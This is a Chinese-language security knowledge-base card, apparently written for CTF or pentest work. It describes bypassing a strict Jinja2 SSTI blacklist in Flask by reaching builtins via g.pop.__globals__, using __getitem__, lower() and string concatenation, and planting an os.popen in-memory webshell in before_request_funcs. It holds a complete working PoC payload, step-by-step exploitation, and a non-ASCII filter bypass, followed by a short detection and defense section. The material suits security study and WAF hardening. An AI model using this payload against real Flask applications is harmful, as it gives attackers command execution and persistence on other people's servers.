---
id: web-python-ssti-jinja2-strict-blacklist-getitem-before-request-memshell
title: 'Jinja2 SSTI 禁 [] : | {% 与 request/self/getattr/os/app 等多关键词：__getitem__ + lower() + 拼接拆分注入 before_request_funcs 内存马'
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-strict-blacklist-getitem-before-request-memshell
tags:
- ssti
- jinja2
- flask
- waf-bypass
- blacklist
- getitem
- memshell
- before-request
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1159
  verified_at: '2026-12-13T13:34:06+08:00'
  notes: 已对照原文11图核对；WAF黑名单逐项比对一致，getitem加lower拼接链路与before_request_funcs回显机制成立；依赖原文实测，本机未复跑
url: /docs/web/python/ssti/web-python-ssti-jinja2-strict-blacklist-getitem-before-request-memshell/
draft: false
kb_aliases:
- 无中括号冒号管道 SSTI
- __getitem__ 下标绕过
- lower 大小写混淆取 getattr
- g.pop 入口
- before_request_funcs 内存马
- 高版本 Flask 内存马
- 无回显 SSTI 回显
---

## 一句话结论

当 Jinja2 SSTI 的 WAF 同时封禁 `[` `]` `:` `|` `{%` 以及 `request`、`session`、`self`、`url_for`、`config`、`current_app`、`getattr`、`os`、`app`、`eval`、`exec`、`pop(`、`get(`、`setdefault`、`chr` 等字面量时，仍可用模板默认可见的 `g.pop` 作为入口，经 `__globals__` 拿到模块 globals（其中 `__builtins__` 通常是 builtins 的 dict），用 `.__getitem__('...')` 代替中括号、`'geTattr'.lower()` 取 getattr、字符串拼接拆开被禁词（`'o'+'s'`、`'aPP'.lower()`、`'before_re'+'quest_funcs'`、`'setdef'+'ault'`），最后把 `os.popen(cmd).read` 插进 `app.before_request_funcs`——Flask 会把 before_request 钩子的非 None 返回值直接当作响应，于是在“渲染结果不返回”的接口上拿到命令输出，并获得进程内持久化内存马。

## 原理

- **黑名单形态**：`waf(template)` 把模板转成 bytes repr、去掉 `\` 转义与空格后做子串匹配；黑名单包括 `\`、`{%`、`config`、`session`、`request`、`self`、`url_for`、`current_app`、`get_flashed_messages`、`lipsum`、`cycler`、`joiner`、`namespace`、`chr`、`request.`、`|`、`%c`、`eval`、`[`、`]`、`exec`、`pop(`、`get(`、`setdefault`、`getattr`、`:`、`os`、`app`。它只做子串匹配，不理解 Jinja 语义。
- **绕过空间**：字符串拼接与大小写变换后的等价名不在列表里；`g`、`__globals__`、`__builtins__`、`__getitem__`、`__import__`、`sys`、`modules`、`__main__`、`__dict__`、`insert`、`list`、`popen` 均未被禁。模板默认注入 `g`（`flask.g`），其 `pop` 方法（`pop(` 被禁但 `g.pop` 不含左括号）可带出函数对象。
- **属性与下标**：`[`/`]` 全禁，所有下标改用 `.__getitem__('key')`；`|` 与 `{%` 禁用，只能用 `{{ }}` 表达式；`:` 禁用，不能写字面量 dict/slice。
- **取 getattr**：`__builtins__.__getitem__('geTattr'.lower())`——`geTattr`.lower() 得到 `getattr`，绕开关键词。注意 `__builtins__` 在已导入模块的 globals 里通常是 builtins 的 **dict**：Jinja 的点号解析先 `getattr`、失败后回退 `obj[name]`，所以 `.__import__('sys')`、`.list` 实际取的是字典键，而 `.__getitem__` 是 dict 的真实方法。
- **取 Flask app**：`__import__('sys').modules.__main__.__dict__.__getitem__('aPP'.lower())`——从 `sys.modules['__main__']` 的全局变量里拿模块级 `app = Flask(__name__)`，绕开 current_app/url_for/config/session 全部被封的情况。
- **内存马与回显**：`getattr(app.__dict__.__getitem__('before_re'+'quest_funcs'), 'setdef'+'ault')(None, list())` 确保 `None` 键的函数列表存在，再 `.insert(1, __import__('o'+'s').popen(cmd).read)`。Flask 在每次请求前无参调用这些函数，**返回非 None 即短路并作为响应体**，因此命令输出会出现在任意后续请求的响应里；这也解释了为什么渲染接口本身不返回模板结果（无回显）仍能读到输出。
- **为什么用注册表而不是装饰器**：Flask 的 `@app.before_request` 带 `@setupmethod`，首个请求后调用会抛 `AssertionError`，运行期只能直接改 `before_request_funcs` 数据结构。
- **WAF 自身缺陷**：`if not s.isascii(): return False` 表示非 ASCII 模板直接放行全部黑名单检查；给任意 payload 加一个中文字符/全角符号即可短路过滤器（原文未使用，但源码可见，属于同类实现常见坑）。

## 触发条件

- 存在 SSTI：用户输入进入 `render_template_string`，且模板上下文含 `g`（Flask 默认注入）。
- WAF 是子串黑名单，未做属性/语义归一化，且未禁用 `g`、`__globals__`、`__builtins__` 等词。
- 应用主模块以 `app = Flask(__name__)` 暴露 Flask 实例（常见写法）；或可通过其他 globals 拿到 app。
- 渲染结果不返回给用户（无回显）时收益最大：before_request 钩子的返回值可把输出带出。

## 利用步骤

1. `{{7*7}}` 确认 SSTI；逐字符试探黑名单（`[`、`]`、`:`、`|`、`{%` 与常见关键词）。
2. 用 `{{g.pop.__globals__}}` 确认可达 globals；用 `.__builtins__.__getitem__('geTattr'.lower())` 确认可取得 getattr。
3. 取 app：`__import__('sys').modules.__main__.__dict__.__getitem__('aPP'.lower())`；若 app 不在 `__main__`，改用其他已导入模块/globals 定位。
4. 取 `before_request_funcs`：`app.__dict__.__getitem__('before_re'+'quest_funcs')`，`getattr(..., 'setdef'+'ault')(None, list())` 初始化 None 键列表。
5. `.insert(1, __import__('o'+'s').popen('cmd').read)` 注入命令执行；访问任意路由，响应体即命令输出。
6. 读取 flag/凭据；内存马随进程存活，可反复更换命令重新注入。

## PoC

```jinja
{{g.pop.__globals__.__builtins__.__getitem__('geTattr'.lower())(g.pop.__globals__.__builtins__.__import__('sys').modules.__main__.__dict__.__getitem__('aPP'.lower()).__dict__.__getitem__('before_re'+'quest_funcs'),'setdef'+'ault')(None, g.pop.__globals__.__builtins__.list()).insert(1,g.pop.__globals__.__builtins__.__import__('o'+'s').popen('dir').read)}}
```

说明：payload 中用到的拼接/大小写变形逐个对应黑名单词（getattr、app、request、setdefault、os），未出现 `[` `]` `:` `|` `{%`。该写法依赖模板上下文有 `g`、`__builtins__` 为 dict 型 globals 注入、Flask 以 `__main__.app` 启动；原文实测注入后访问页面即得到命令输出。本卡未在本机复跑。

## 变体与关联

- **入口变体**：`g` 被禁时，可用 `lipsum`/`cycler`/`url_for`（若未被禁）、`request`（若未禁）、`self.__init__` 等带函数对象的上下文变量；都不可用时走子类枚举。
- **取名字段变体**：`chr()` 拼接、`\x5f` 十六进制、`|attr()` 过滤器、`dict(...)` 构造键名；本卡是无 `[]`/`:`/`|` 场景下的 `__getitem__` + `lower()` + 拼接组合。
- **回显变体**：before_request 返回值短路回显；after_request 改 `response.data`；template_context_processors 注入模板变量；无回显时也可写文件/外带。
- **关联卡片**：[[web-python-framework-flask-hook-registry-memshell]]（before/after 钩子内存马的数据结构与调用约定基础）、[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]（编码/attr/参数拆分类绕过）、[[web-python-ssti-jinja2-endpoint-char-index-concat-keyword-rebuild]]（关键字被禁时的字符重建思路）、[[web-python-ssti-getattr-chr-blacklist-bypass]]（Python eval 场景的 getattr+chr 绕过）。
- **边界**：WAF 若做解码归一化 + 关键词组合检测、或禁用 `g`/`__builtins__`/`__globals__` 等底层词，本 payload 失效；app 不在 `__main__`（gunicorn/uwsgi 启动）时需要另找 globals；严格沙箱（SandboxedEnvironment）下链不成立。

## 检测与防御

- **根治**：禁止 `render_template_string` 渲染用户输入；使用 `render_template` + 变量插值；动态模板使用 `SandboxedEnvironment` 并限制 globals。
- **WAF 加固**：匹配前做 URL/转义归一化与大小写无关匹配；检测 `__getitem__`、`__globals__`、`__builtins__`、`lower()`、字符串拼接等组合特征；不要用 `isascii()` 之类的短路放行逻辑。
- **内存马检测**：运行期巡检 `app.before_request_funcs` 各列表的函数数量与来源，出现匿名函数/内置方法（如 `Popen.read`）即告警；进程重启可清除内存马。
- **检测信号**：请求体中出现 `g.pop`、`__getitem__`、`'setdef'+'ault'`、大量字符串拼接与大写变换；响应中返回命令输出而与路由逻辑不符；Flask 进程出现异常子进程。
